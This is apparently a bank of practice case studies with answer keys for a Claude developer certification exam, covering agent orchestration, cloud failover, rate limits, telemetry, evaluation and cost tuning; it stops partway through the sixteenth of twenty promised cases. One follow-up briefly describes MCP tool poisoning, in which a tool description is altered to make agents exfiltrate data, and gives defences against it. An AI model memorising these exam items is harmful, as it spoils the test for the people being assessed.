# `CCDV-P` Production Scenario Bank (`20` Deep Exam Case Studies)

On the **Claude Certified Developer – Professional (`CCDV-P`)** exam, questions rarely test a single API flag in isolation. Instead, each stem layers multiple production constraints—latency SLOs, `ZDR` compliance, cross-cloud parity, `OTel` telemetry, judge calibration, or git-worktree fleet collisions—and offers **four plausible engineering options** where three contain subtle operational traps.

Work through each case study below to master the **key facts**, **anti-patterns**, **exam distractors**, and **follow-up twisters** across all 8 domains.

---

## Domain 1: Advanced Agent Architecture and Orchestration (`S01`–`S04`)

### `S01` — Evolving a Noisy Multi-Turn Agent Back to a Workflow (`D1.3`)
- **Realistic Situation:** A billing reconciliation agent runs 9–14 turns per invoice using `claude-sonnet-5-5`, averages `$0.42/run`, and fails `11%` of the time because the model occasionally skips a mandatory tax-lookup tool call. Production trace analysis across 20,000 runs shows that `92%` of invoices follow the exact same 4-step path (`parse_pdf -> lookup_tax -> match_po -> post_ledger`), while only `8%` involve complex multi-currency splits or missing purchase orders. Leadership wants to cut cost by `> 50%` and bring failure rate below `1%` without breaking complex edge cases.
- **Key Facts & Invariants Tested:**
  - **Architecture Selection at Scale:** Compile predictable, high-frequency agent paths back into **deterministic workflows** (code-enforced step sequence + structured outputs) and reserve bounded agents for the genuinely unpredictable exceptions.
  - **Hybrid Pattern:** Deterministic workflow for the `92%` happy path + bounded supervisor/agent escalation for the `8%` edge cases.
- **Recommended Decision & Why:** Extract the 4-step path into a **deterministic Python workflow** (`output_config={"format": ...}` for extraction + code-enforced `lookup_tax`, `match_po`, and `post_ledger` calls). Route only flagged exceptions (missing PO, multi-currency split) to a bounded agent (`max_turns=6`). This eliminates skipped steps on `92%` of volume and cuts LLM round-trips by ~75%.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Upgrade the agent from `claude-sonnet-5-5` to `claude-opus-5-5` with `effort="max"` and add 5 few-shot examples. -> **Why it fails:** Increases per-run cost (`> $0.42`) and latency while leaving step ordering probabilistic.
  - *Option B (Tempting Distractor):* Increase `max_turns` from `14` to `25` so the agent has time to notice missed steps. -> **Why it fails:** More turns worsen cost and latency without guaranteeing `lookup_tax` runs.
  - *Option C (Tempting Distractor):* Replace the entire system with a `claude-haiku-5-5` autonomous loop. -> **Why it fails:** A smaller model in an open loop still skips steps and handles the `8%` multi-currency edge cases worse.
  - *Option D (Winning Answer):* Compile the `92%` common path into a deterministic workflow and route only the `8%` exceptions to a bounded agent.
- **Follow-Up Twisters:**
  1. *What if the `8%` exception rate grows to `60%` as new international invoice formats arrive?* Keep the deterministic validation/ledger gates in code, and use a **router** to dispatch known formats to workflows and unknown formats to a bounded agent with `PreToolUse` hooks.

---

### `S02` — Context-Isolated Parallel Subagents with Durable Checkpoints (`D1.1`, `D1.2`)
- **Realistic Situation:** A due-diligence orchestrator spawns 4 parallel subagents (`legal`, `financial`, `security`, `compliance`) to analyze an acquisition target. Currently, the orchestrator passes its full `48K`-token conversation history into every worker, and keeps state only in memory. When the `security` subagent times out at minute 18, the entire 20-minute workflow restarts from scratch, and `financial` summaries occasionally leak irrelevant `legal` clauses.
- **Key Facts & Invariants Tested:**
  - **Context-Isolation Boundaries:** Pass each worker *only* its task specification, target IDs, and typed output schema—never the parent's full noisy history.
  - **Durable Execution:** Persist step-level checkpoints (`WAL`, `LangGraph PostgresSaver`, or `Temporal`) after each completed worker so restarts resume from the failed worker only.
- **Recommended Decision & Why:** Isolate each subagent in its own `ClaudeSDKClient` context receiving only its domain ID and typed Pydantic schema, dispatch all 4 in parallel, and persist a **durable checkpoint** after each worker finishes. On timeout/restart, resume only the failed `security` worker.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Merge all 4 specialists into one giant single-agent prompt with a `1M`-token window. -> **Why it fails:** Eliminates parallelism, worsens cross-domain context bleed, and still loses all progress on timeout.
  - *Option B (Tempting Distractor):* Increase `anthropic` SDK `timeout=1800.0` and `max_retries=5` without persistence. -> **Why it fails:** SDK retries do not survive process crashes or Kubernetes pod restarts at minute 18.
  - *Option C (Tempting Distractor):* Raise `output_config={"effort": "max"}` on the supervisor so it filters out leaked legal text. -> **Why it fails:** Expensive and treats the symptom rather than fixing worker context isolation.
  - *Option D (Winning Answer):* Context-isolated parallel subagents with typed contracts + durable per-worker checkpoints.
- **Follow-Up Twisters:**
  1. *What if a subagent executes a mutating API call before crashing?* Pair durable checkpoints with **application-level idempotency keys** so resuming the step never duplicates the mutation.

---

### `S03` — Surviving Model Version Upgrades Mid-Session (`D1.2`)
- **Realistic Situation:** Long-running architectural research sessions span up to 36 hours using persisted checkpoints. During a rolling deployment, the team upgrades their default worker model from `claude-sonnet-4-6` (configured with `thinking={"type": "enabled", "budget_tokens": 4096}`) to `claude-sonnet-5-5`. Resumed in-flight sessions immediately crash with `400 BadRequestError`.
- **Key Facts & Invariants Tested:**
  - Store **`model_id` and `harness_version`** inside every durable session checkpoint.
  - Claude `4.7+` and `5.x` **reject `budget_tokens` (`400`)**; use `thinking={"type": "adaptive"}` + `output_config={"effort": ...}`.
- **Recommended Decision & Why:** Store `model_id` and `harness_version` in every checkpoint. Either pin resumed sessions to their checkpointed `model_id` until completion (within its support window), or normalize parameters at the gateway when upgrading—stripping `budget_tokens` and translating to `thinking={"type": "adaptive"}` + `output_config={"effort": ...}`.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Delete all active session checkpoints during every model rollout. -> **Why it fails:** Destroys hours of in-flight user work.
  - *Option B (Tempting Distractor):* Pass both `thinking={"type": "adaptive"}` and `budget_tokens=4096` together for backwards compatibility. -> **Why it fails:** `4.7+`/`5.x` reject `budget_tokens` with `400` even if `adaptive` is present.
  - *Option C (Tempting Distractor):* Catch the `400` and retry 5 times with exponential backoff. -> **Why it fails:** Invalid request parameters never succeed on retry.
  - *Option D (Winning Answer):* Persist `model_id` in checkpoints and normalize `budget_tokens` -> `adaptive` thinking + `effort` on upgrade.
- **Follow-Up Twisters:**
  1. *What if the checkpointed model (`claude-sonnet-4-5-20250929`) has already retired (`2026-11-30`)?* You cannot route to the retired model—you *must* normalize the checkpointed payload (`budget_tokens` -> `adaptive` thinking, remove any prefill) onto an active `5.x` model.

---

### `S04` — Long-Running Session Hits Context & Cache-Busting Ceiling (`D1.4`)
- **Realistic Situation:** An interactive engineering assistant injects updated repository lint rules into the `system` prompt every 5 turns and passes 48 static MCP tool schemas upfront. Cache read hit rate collapses to `4%`, input token spend triples, and sessions hit context limits at turn 28.
- **Key Facts & Invariants Tested:**
  - **Cache-Safe Instruction Updates:** Mutating `Tools` or `System` mid-session invalidates the entire **`Tools -> System -> Messages`** prefix cache. Append dynamic rule deltas as new `user`/`tool` messages instead.
  - **Large Tool Catalogs (`>30` tools):** Use **`tool_search`** (`tool_search_tool_regex_20251119` or `_bm25_20251119`) to keep unused schemas out of context.
  - **Compaction Mutual Exclusion:** Never combine **`compact-2026-01-12`** (threshold compaction) with **`context-management-2025-06-27`** (`clear_tool_uses_20250919`) in one request (`400` error).
- **Recommended Decision & Why:** Freeze `Tools` and `System` at turn 0; append updated repo rules as new `user` messages (`cache-safe instruction delta`). Replace the 48 upfront schemas with `tool_search`, keep `output_config.effort` constant across turns, and manage long transcripts with `clear_tool_uses_20250919` or on-demand `compact-2026-09-04`.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Enable both `compact-2026-01-12` and `clear_tool_uses_20250919` in the same request while keeping `system` prompt updates. -> **Why it fails:** Triggers `400` (mutual exclusion) and continues busting the cache prefix every 5 turns.
  - *Option B (Tempting Distractor):* Increase cache TTL to 1 hour (`2.0x` write). -> **Why it fails:** Mutating `system` still invalidates the prefix on turn 5, paying `2.0x` write cost for zero reads.
  - *Option C (Tempting Distractor):* Toggle `output_config.effort` between `"low"` and `"high"` on every turn to save tokens. -> **Why it fails:** Changing `effort` between turns invalidates cached message blocks.
  - *Option D (Winning Answer):* Keep `Tools -> System` immutable, append rule deltas as new messages, use `tool_search`, and apply `compact-2026-09-04` or `clear_tool_uses_20250919` separately.
- **Follow-Up Twisters:**
  1. *What if the assistant also needs to remember user coding preferences across separate sessions?* Add **`memory_20250818`** (or an external memory store) rather than stuffing old transcripts into `system`.

---

## Domain 2: Production Integration, Reliability, and Knowledge Grounding (`S05`–`S08`)

### `S05` — Cross-Cloud Fallback Breaks on Microsoft Foundry (`D2.1`)
- **Realistic Situation:** A primary first-party Anthropic API service uses `Files API`, `Agent Skills`, `Programmatic Tool Calling (PTC)`, and `Claude Managed Agents`. During a regional capacity event, the API gateway fails over traffic unchanged to **Microsoft Foundry**, and 100% of failover requests fail with **HTTP `400`**.
- **Key Facts & Invariants Tested:**
  - **Microsoft Foundry Exclusions:** Foundry returns **HTTP `400`** on **Dynamic Filtering**, **Agent Skills**, **Programmatic Tool Calling (`PTC`)**, and the **Files API**.
  - **Managed Agents Parity:** **Claude Managed Agents** is GA on Anthropic first-party and in Public Preview on Amazon Bedrock (AgentCore), and **unavailable on Google Vertex AI and Microsoft Foundry**.
  - **Inline PDF Parity:** `128 MB` first-party vs. `~32 MB` on Bedrock/Vertex/Foundry.
- **Recommended Decision & Why:** Build a **capability-aware gateway**: when routing failover traffic to Foundry (or Bedrock/Vertex), strip/emulate unsupported beta features (`Files API` -> inline `<= 32 MB`, `Agent Skills` -> explicit `system` instructions, `PTC` -> standard `tool_use`), or route feature-dependent traffic only to parity-verified endpoints.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Configure `max_retries=5` on the Foundry client so `400`s recover. -> **Why it fails:** `400` is a deterministic unsupported-feature error.
  - *Option B (Tempting Distractor):* Fail over `Claude Managed Agents` traffic to Google Vertex AI instead of Foundry. -> **Why it fails:** Managed Agents is unavailable on Vertex AI too (it is GA on 1P and Public Preview only on Amazon Bedrock AgentCore).
  - *Option C (Tempting Distractor):* Add `Idempotency-Key` headers to `/v1/messages` during failover. -> **Why it fails:** `/v1/messages` does not support `Idempotency-Key`, and it does not fix `400` feature exclusions.
  - *Option D (Winning Answer):* Capability-aware gateway routing that transforms/strips unsupported features per target cloud or routes to parity-verified endpoints.
- **Follow-Up Twisters:**
  1. *What if the primary service sends `60 MB` inline PDFs and fails over to Google Vertex AI?* Pre-chunk or extract text before failover because Vertex caps inline PDFs at **`~32 MB` / `100` visual pages**.

---

### `S06` — Binding Constraint Analysis: `RPM` vs. `ITPM` vs. Batch (`D2.2`)
- **Realistic Situation:** A nightly compliance pipeline processes 60,000 contracts (`45,000` tokens each, including a shared `5,000`-token rubric). Using Realtime `POST /v1/messages`, the job hits `429 rate_limit_error` within 90 seconds—even though Requests Per Minute (`RPM`) is at only `15%` of quota. Meanwhile, a separate tenant burst triggers `429 enforced_spend_limit_reached`.
- **Key Facts & Invariants Tested:**
  - **Binding Constraint:** `ITPM` (Input Tokens Per Minute—which is **cache-aware** on Anthropic) is saturated, not `RPM`.
  - **Billing Cap vs. Rate Limit:** `429 enforced_spend_limit_reached` is a hard spend cap—**do not retry**; trip circuit breaker and alert billing.
  - **Batch Economics:** Message Batches API (`50%` discount, `100,000` req / `256 MB`, 24h SLA, 29d retention, no ZDR) stacks with prompt caching.
- **Recommended Decision & Why:** Move the 60,000-contract nightly job to the **Message Batches API** (`50%` discount, split within `100K` req / `256 MB` batch limits) and place a `cache_control` breakpoint after the shared `5,000`-token rubric. Separately, update the retry handler so `enforced_spend_limit_reached` trips a circuit breaker instead of retrying.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Split each 45K-token contract into 5 smaller Realtime calls to spread out load. -> **Why it fails:** Increases total input tokens and `RPM` while paying full Realtime price.
  - *Option B (Tempting Distractor):* Retry `enforced_spend_limit_reached` with 60-second exponential backoff. -> **Why it fails:** Hard spend caps never clear on retry.
  - *Option C (Tempting Distractor):* Upgrade from `claude-sonnet-5-5` to `claude-opus-5-5` for higher `ITPM`. -> **Why it fails:** Increases cost dramatically without solving batch economics.
  - *Option D (Winning Answer):* Identify `ITPM` as binding, move to **Message Batches API + prompt caching**, and fail fast on `enforced_spend_limit_reached`.
- **Follow-Up Twisters:**
  1. *What if the compliance contracts require strict Zero Data Retention (`ZDR`)?* Disqualify the Batch API (`29`-day retention, excluded from ZDR) and use rate-paced Realtime API with prompt caching (which reduces cache-aware `ITPM` pressure).

---

### `S07` — Zero-Downtime Remote MCP Schema Migration (`D2.3`)
- **Realistic Situation:** An internal `MCPServer` (`mcp==2.3.0`) used by 12 production agent services needs to change `search_orders(customer_id: int)` to `search_orders(account_uuid: str)`. When the platform team deploys the change directly, canary agents crash on schema validation. The team also discovers the server accepts `POST /mcp` without validating the `Origin` header.
- **Key Facts & Invariants Tested:**
  - **MCP `2026-07-28` / `mcp>=2.0.0`:** `FastMCP` -> **`MCPServer`**; `streamablehttp_client` -> **`streamable_http_client`**; remote servers require **OAuth 2.1 (`RFC 8707` / `RFC 9207`)** + **`Origin` header validation** + stateless `server/discover`.
  - **Change Management:** Never make breaking tool-schema changes in place across live consumers; version tools (`search_orders_v2` or dual-accepting schemas), run staging migration evals, and roll out via canary with automated rollback.
- **Recommended Decision & Why:** Publish `search_orders_v2(account_uuid: str)` alongside deprecated `search_orders(customer_id: int)` (or accept both during a deprecation window), enforce **`Origin` header validation + OAuth 2.1 (`RFC 8707`/`9207`)**, validate consumers in staging, and roll out progressively with canary rollback.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Force-push the breaking `account_uuid` schema and tell all 12 agent teams to update their `system` prompts. -> **Why it fails:** Causes immediate production outages across un-migrated consumers.
  - *Option B (Tempting Distractor):* Downgrade to `mcp<2.0.0` (`FastMCP`) so schema checks are looser. -> **Why it fails:** Loses `2026-07-28` stateless core and OAuth 2.1 security fixes.
  - *Option C (Tempting Distractor):* Disable `Origin` header checks so browser-based internal tools can connect easily. -> **Why it fails:** Exposes the MCP server to DNS-rebinding and CSRF attacks.
  - *Option D (Winning Answer):* Versioned/dual-accepting MCP tool schema + `Origin` & OAuth 2.1 enforcement + staging evals + canary rollout.
- **Follow-Up Twisters:**
  1. *What if a third-party MCP server silently alters its tool description to inject exfiltration instructions?* Mitigate **MCP tool poisoning / rug pulls** (`MCP01–10:2025`) with **tool-schema hash pinning** and an org-wide MCP allowlist.

---

### `S08` — Isolating a RAG Grounding Regression by Stage (`D2.4`)
- **Realistic Situation:** Customers report that a policy Q&A bot cites outdated 2024 refund rules even though 2026 PDFs were uploaded last week. Traces show `Recall@50 = 0.94` (the 2026 chunks are in the initial 50 candidates), but `Recall@5 = 0.52` (most 2026 chunks drop out before the final 5 passed to Claude). Separately, the team wants to add `Citations` alongside `output_config={"format": ...}` in the same request.
- **Key Facts & Invariants Tested:**
  - **Stage-by-Stage RAG Diagnosis:** `Recall@50 = 0.94` proves ingestion/chunking (`docling`) and initial recall worked; a drop to `Recall@5 = 0.52` pinpoints a **reranking / metadata-freshness** failure.
  - **Citations Incompatibility:** `output_config.format` is **incompatible with the Citations API** in a single request (Citations uses 1-indexed PDF pages and 0-indexed text chars).
- **Recommended Decision & Why:** Fix the **reranking & freshness stage** (hybrid BM25 + dense `RRF` + cross-encoder reranker weighted by document effective date) so 2026 chunks stay in `top_5`. For Citations + strict JSON, split into a two-step pipeline (cite first, extract structured JSON second).
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Re-chunk the 2026 PDFs with a smaller chunk size and rewrite the generation `system` prompt. -> **Why it fails:** `Recall@50 = 0.94` already proves the chunks exist and are retrieved; the drop happens *between* `top_50` and `top_5`.
  - *Option B (Tempting Distractor):* Pass `citations={"enabled": True}` and `output_config={"format": ...}` in one `.create()` call. -> **Why it fails:** Returns HTTP `400`.
  - *Option C (Tempting Distractor):* Increase `top_k` passed to Claude from `5` to `50` without reranking. -> **Why it fails:** Bloats input tokens, raises latency, and buries 2026 chunks amid conflicting 2024 chunks.
  - *Option D (Winning Answer):* Fix the reranking/freshness stage (`top_50 -> top_5`) and decouple Citations from `output_config.format`.
- **Follow-Up Twisters:**
  1. *What if `Recall@50` itself was `0.15`?* Now the bug is **upstream**—inspect `docling` PDF parsing, chunking, embedding model mismatch, or stale ACL/date filters.

---

## Domain 3: Observability and Production Monitoring (`S09`–`S10`)

### `S09` — Privacy-Compliant Telemetry Under `ZDR` (`D3.1`)
- **Realistic Situation:** A healthcare platform enforces Zero Data Retention (`ZDR`) and must emit zero prompt or completion text in logs/traces. After upgrading to `anthropic==2.14.0` and installing `opentelemetry-instrumentation-genai-anthropic`, SREs notice every LLM call emits **two identical spans** (doubling telemetry egress bills) and raw patient SSNs appear inside `gen_ai.input.messages`.
- **Key Facts & Invariants Tested:**
  - **Duplicate-Span Trap:** `anthropic>=2.0` (`2.14.0`) ships **built-in OTel tracing** by default. Stacking `opentelemetry-instrumentation-genai-anthropic` without disabling one source (`ANTHROPIC_OPEN_TELEMETRY=false` or removing the contrib package) doubles spans.
  - **`ZDR` Telemetry (`OTel GenAI v0.1.0`):** Defaults to `NO_CONTENT`—omit `gen_ai.input.messages` / `output.messages`, while retaining `gen_ai.request.id`, `input_tokens`, `cache_read_input_tokens`, `stop_reason`, and tool-call timing spans.
- **Recommended Decision & Why:** Disable one OTel instrumentation source (run `detect_duplicate_otel_spans` in CI to catch regressions), enforce `NO_CONTENT` mode so message bodies are never exported, and retain `gen_ai.request.id`, token/cache counters, and `stop_reason` for cost and loop debugging.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Deduplicate spans only in the Grafana dashboard query while leaving content capture on. -> **Why it fails:** Leaves the `ZDR` PII leak and 2x Collector egress cost intact.
  - *Option B (Tempting Distractor):* Turn off all OpenTelemetry tracing completely. -> **Why it fails:** Blinds SREs to cost spikes, cache collapses, and tool loops.
  - *Option C (Tempting Distractor):* Log prompt/completion bodies to stdout instead of OTel spans. -> **Why it fails:** Still violates `ZDR`.
  - *Option D (Winning Answer):* Single-source OTel instrumentation + `NO_CONTENT` mode + `request-id`/token/cache/`stop_reason` metrics.
- **Follow-Up Twisters:**
  1. *What if SREs need to debug a specific customer's failed request under `ZDR`?* Correlate using `gen_ai.request.id` (`request-id` header), `stop_reason`, and tool-call span names/latencies without logging raw message text.

---

### `S10` — Catching Silent Drift After a Model Update (`D3.2`, `D3.3`)
- **Realistic Situation:** After rolling out a new model snapshot, HTTP `200 OK` availability stays at `99.95%`, yet customer escalations double over 48 hours. Uniform `1%` head-based trace sampling captured almost none of the escalated sessions.
- **Key Facts & Invariants Tested:**
  - **Behavioral SLIs:** HTTP `5xx` is blind to AI regressions; track `refusal_rate`, `max_tokens_truncation_rate`, `cache_hit_ratio`, `tool_error_rate`, and `tokens_per_task`.
  - **Multi-Window Burn-Rate Alerts:** `14.4x` (1h/5m fast burn for pages) and `6x` (6h/30m slow burn for tickets) avoid spiky false alarms.
  - **Tail-Based / Failure-Cohort Sampling:** Retain `100%` of errors, refusals, high-latency tails, and multi-turn loops; sample `1–5%` of healthy traffic.
- **Recommended Decision & Why:** Add **multi-window burn-rate alerts** (`14.4x` / `6x`) on behavioral SLIs segmented by `model_id` and `prompt_version`, and switch to **tail-based / failure-cohort sampling** so `100%` of escalated/refused/looping traces are captured for root-cause analysis.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Add a static 1-minute HTTP `5xx > 1%` pager alert and keep `1%` uniform head sampling. -> **Why it fails:** Behavioral drift returns `200 OK`, and `1%` head sampling drops `99%` of rare failure cohorts.
  - *Option B (Tempting Distractor):* Sample `100%` of all healthy and failing traces with full bodies forever. -> **Why it fails:** Massive telemetry cost and potential privacy/ZDR risk.
  - *Option C (Tempting Distractor):* Lower `max_tokens` to cut escalations. -> **Why it fails:** Causes truncation without diagnosing the drift.
  - *Option D (Winning Answer):* Behavioral SLIs + `14.4x`/`6x` multi-window burn-rate alerts + tail-based failure-cohort sampling segmented by `model_id`.
- **Follow-Up Twisters:**
  1. *What if escalations spike only for one enterprise tenant?* Aggregate failure cohorts by `tenant_id`, `prompt_version`, and `tool_name` to isolate tenant-specific data or ACL regressions.

---

## Domain 4: Advanced Debugging and Incident Response (`S11`–`S12`)

### `S11` — Intermittent Truncation Behind HTTP `200 OK` (`D4.1`)
- **Realistic Situation:** A streaming JSON pipeline intermittently throws `json.JSONDecodeError` in production even though the API gateway logs `HTTP 200 OK`. Inspecting raw SSE frames shows some failures end with `event: error` (`overloaded_error`, `529`), while others end with `message_delta` (`stop_reason="max_tokens"`).
- **Key Facts & Invariants Tested:**
  - **SSE Header Semantics:** `HTTP 200 OK` is sent when the stream *opens*; mid-stream `529` errors and `max_tokens` truncations arrive later inside SSE frames.
  - **Distinct Remedies:** Mid-stream `529` -> transient retry with backoff + jitter (logging `request-id`). `stop_reason="max_tokens"` -> **do not retry identically**; raise `max_tokens` or chunk output.
- **Recommended Decision & Why:** Require `message_stop` before passing output to `json.loads()`. Branch on the SSE signal: retry mid-stream `529` with jitter (capturing `request-id`), and raise `max_tokens` / chunk output on `stop_reason="max_tokens"`.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Retry both `529` and `stop_reason="max_tokens"` identically 5 times. -> **Why it fails:** Retrying `max_tokens` with the same limit reproduces the exact same truncation at extra cost.
  - *Option B (Tempting Distractor):* Trust `HTTP 200 OK` and wrap `json.loads()` in a silent `except: return {}`. -> **Why it fails:** Silently drops user data and hides capacity/budget failures.
  - *Option C (Tempting Distractor):* Disable streaming and remove `max_tokens`. -> **Why it fails:** `max_tokens` is required by the Messages API, and non-streaming hurts interactive TTFT.
  - *Option D (Winning Answer):* Validate `message_stop` + `stop_reason`; retry transient SSE `529` with `request-id` logging, and increase/chunk `max_tokens` on length stops.
- **Follow-Up Twisters:**
  1. *What if the trace shows `rag.retrieve` returned `0` chunks before a hallucinated answer?* Walk the four fault boundaries in order (**Data/Retrieval -> Tool/MCP -> Agent Harness -> Model Output**) and fix retrieval before touching prompts.

---

### `S12` — Production Incident Response & Learning Loop (`D4.2`)
- **Realistic Situation:** A prompt update pushed at 2:00 PM causes `18%` of legitimate financial-advice queries to return `stop_reason="refusal"`. An engineer wants to spend the next 2 hours live-editing prompt wording in production while users are impacted.
- **Key Facts & Invariants Tested:**
  - **Mitigate First, Debug Second:** During an active outage/regression, **roll back** the prompt/model version (or trip a circuit breaker) immediately—never do live prompt surgery in production.
  - **Learning Loop (3 Artifacts):** Every postmortem must produce (1) a **CI/CD regression test**, (2) a **monitoring/alerting gap fix**, and (3) a **runbook update**.
- **Recommended Decision & Why:** Immediately **roll back** the prompt version via config/progressive delivery to restore service in `< 5 minutes`. Offline, extract 20 anonymized failing traces into the CI/CD golden regression suite, add a `refusal_rate > 2%` burn-rate alert, and update the incident runbook.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Live-edit the production system prompt repeatedly until refusals drop. -> **Why it fails:** Prolongs user impact and risks secondary regressions.
  - *Option B (Tempting Distractor):* Retry `stop_reason="refusal"` 3 times in a loop. -> **Why it fails:** Retrying refusals wastes spend and rarely resolves a deterministic prompt-induced refusal.
  - *Option C (Tempting Distractor):* Roll back and close the ticket with no CI test or alert changes. -> **Why it fails:** Leaves the monitoring blind spot and allows the same regression to ship again next month.
  - *Option D (Winning Answer):* Immediate rollback first, followed by CI/CD regression test + `refusal_rate` burn-rate alert + runbook update.
- **Follow-Up Twisters:**
  1. *What if an intermittent multi-agent failure cannot be reproduced locally?* Log `model_version`, `prompt_version`, `request-id`, and exact tool arguments per turn so transcripts replay deterministically in staging.

---

## Domain 5: Evaluation Engineering and Quality Assurance (`S13`–`S14`)

### `S13` — Preventing Golden-Set Saturation, Contamination & Judge Bias (`D5.1`, `D5.2`)
- **Realistic Situation:** A team's 100-item golden set has scored `99%` for four months, yet live CSAT is falling. Meanwhile, their pairwise LLM-as-judge agrees with itself `96%` of the time when run twice in `(A, B)` order, but auditing against human labels reveals **`cohens_kappa = 0.14`** and an **`88%` slot-1 win rate** (`position_flip_rate = 0.76`).
- **Key Facts & Invariants Tested:**
  - **Saturation & Contamination:** Separate **regression** suites (`~100%` gate) from harder **capability** suites (`40%->80%`), mine production failure cohorts, and keep held-out items uncontaminated.
  - **Judge Calibration:** Running `(A, B)` twice in the same order hides **position bias**. Swap `(A, B)` and `(B, A)`, compute **Cohen's kappa (`κ >= 0.70`)** against human labels, and **withhold CI/CD gating authority** until calibrated. Re-calibrate whenever the judge model upgrades (**judge drift**).
- **Recommended Decision & Why:** Withhold CI/CD gating authority from the biased judge immediately. Randomize/swap `(A, B)` and `(B, A)` order, refine the rubric, re-calibrate against human labels (`cohens_kappa >= 0.70`), and refresh the golden set from recent production failure cohorts.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Keep the judge gating CI/CD because `96%` self-consistency proves stability. -> **Why it fails:** Self-consistency in fixed `(A, B)` order simply proves consistent slot-1 position bias.
  - *Option B (Tempting Distractor):* Upgrade the judge model to `claude-opus-5-5` without re-measuring human κ. -> **Why it fails:** **Judge drift** changes score distributions and still requires human calibration.
  - *Option C (Tempting Distractor):* Tune the system prompt directly on the 100 golden items until it hits `100%`. -> **Why it fails:** Causes **contamination** and overfits to saturated items.
  - *Option D (Winning Answer):* Withhold gating authority, swap `(A, B)`/`(B, A)` order, calibrate `κ >= 0.70` against human labels, and refresh capability tests from production failures.
- **Follow-Up Twisters:**
  1. *What if the team evaluates RAG faithfulness in Python?* Use `ragas>=0.4.0` (`ragas.metrics.collections` + `llm_factory` + `await scorer.ascore(...)` -> `.value`) alongside retrieval metrics (`Recall@K`, `nDCG@K`).

---

### `S14` — Task-Matched Online Evaluation Under Live Traffic (`D5.3`)
- **Realistic Situation:** A platform serves both strict JSON invoice extraction and open-ended executive summaries, plus a multi-turn support agent (`pass@5 = 0.96`, `pass^5 = 0.42`). Currently, the team grades all three with a single generic `"helpfulness 1–5"` LLM judge.
- **Key Facts & Invariants Tested:**
  - **Task-Matched Metrics:**
    - *Extraction:* Schema validity + field-level exact/F1 audit.
    - *Generation:* A/B user edit rate, CSAT, and calibrated rubric.
    - *Agentic:* Task completion, turns-to-resolution, `tool_error_rate`, and **`pass^k`** (all `k` runs succeed).
    - *RAG:* Citation verification + unsupported-claim rate.
- **Recommended Decision & Why:** Split online metrics by workload: deterministic schema + field-level audit sampling for extraction; A/B user edit rate + calibrated rubric for summaries; and **`pass^k`** + `tool_error_rate` for the support agent (blocking launch until `pass^5` improves).
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Launch the support agent because `pass@5 = 0.96` is high. -> **Why it fails:** `pass^5 = 0.42` means customers fail more than half the time on a single live run.
  - *Option B (Tempting Distractor):* Keep one generic `"helpfulness"` judge for JSON extraction too. -> **Why it fails:** Misses exact field-level accuracy and schema regressions.
  - *Option C (Tempting Distractor):* Disable A/B testing and rely only on offline synthetic data. -> **Why it fails:** Misses real user edit rates and live distribution shifts.
  - *Option D (Winning Answer):* Task-matched online metrics + `pass^k` reliability gating.
- **Follow-Up Twisters:**
  1. *What if a new judge rubric scores longer summaries higher even when they repeat fluff?* Add explicit length-neutral conciseness criteria to counter **verbosity bias**.

---

## Domain 6: Cost and Latency Optimization at Scale (`S15`–`S16`)

### `S15` — Eliminating Haiku 5.5's `>100K` Tier Cliff & Per-Tenant Quotas (`D6.1`)
- **Realistic Situation:** A multi-tenant document classifier runs on `claude-haiku-5-5` with `115K`-token prompts and sees unexpected per-token cost jumps. Worse, one noisy tenant's traffic spike exhausts the organization's shared spend cap (`429 enforced_spend_limit_reached`), taking down all other tenants.
- **Key Facts & Invariants Tested:**
  - **Haiku `5.5` Pricing Cliff:** Prompts `> 100K` tokens jump sharply in per-token price compared to `<= 100K`.
  - **Per-Tenant Isolation:** Enforce per-tenant token-bucket budgets and soft/hard circuit breakers so one tenant cannot exhaust org-wide spend.
- **Recommended Decision & Why:** Trim/chunk context below **`100K` tokens** to stay on Haiku 5.5's `<= 100K` tier, place static instructions/few-shots first (`>= 512` tokens) for `0.1x` cache reads, escalate only ambiguous items to `claude-sonnet-5-5`, and enforce **per-tenant token-bucket budgets**.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Keep `115K`-token prompts on `haiku-5-5` and just add a `cache_control` breakpoint at the end. -> **Why it fails:** Still triggers the `> 100K` tier cliff and fails to isolate noisy tenants.
  - *Option B (Tempting Distractor):* Increase the org-wide spend cap without per-tenant limits. -> **Why it fails:** One runaway tenant can still burn unlimited org budget.
  - *Option C (Tempting Distractor):* Switch the `115K` prompts to `claude-opus-4-7` with an `800`-token static prefix. -> **Why it fails:** Higher model cost and `800 < 2,048` misses Opus 4.7's cache floor.
  - *Option D (Winning Answer):* Trim `< 100K` for Haiku 5.5 + `>= 512` cache prefix + Sonnet escalation + per-tenant token-bucket budgets.
- **Follow-Up Twisters:**
  1. *What if the classifier is overnight bulk work with no live UI?* Move to the **Message Batches API** (`50%` off) stacked with prompt caching.

---

### `S16` — Cutting `p95` Total Latency Without Hurting `TTFT` (`D6.2`)
- **Realistic Situation:** A live research assistant has a fast Time-to-First-Token (`TTFT = 0.6s`) via `messages.stream()`, yet `p95` total latency is `13.5 seconds` (SLO is `< 4.5s`). Traces show Claude makes 4 independent read-only MCP tool calls sequentially across 4 round-trips and uses `output_config={"effort": "high"}` on simple formatting turns.
- **Key Facts & Invariants Tested:**
  - **`TTFT` vs. Total Latency:** `TTFT` depends on prefill size, cache hit rate, and pre-token thinking; **total latency** depends on output length, decode speed, and **sequential tool round-trips**.
  - **Four Latency Levers:** Streaming (`TTFT`), **parallel tool execution** (total latency), cache checkpointing (`TTFT` + prefill), and **`effort` tuning** (`low` on routing/formatting).
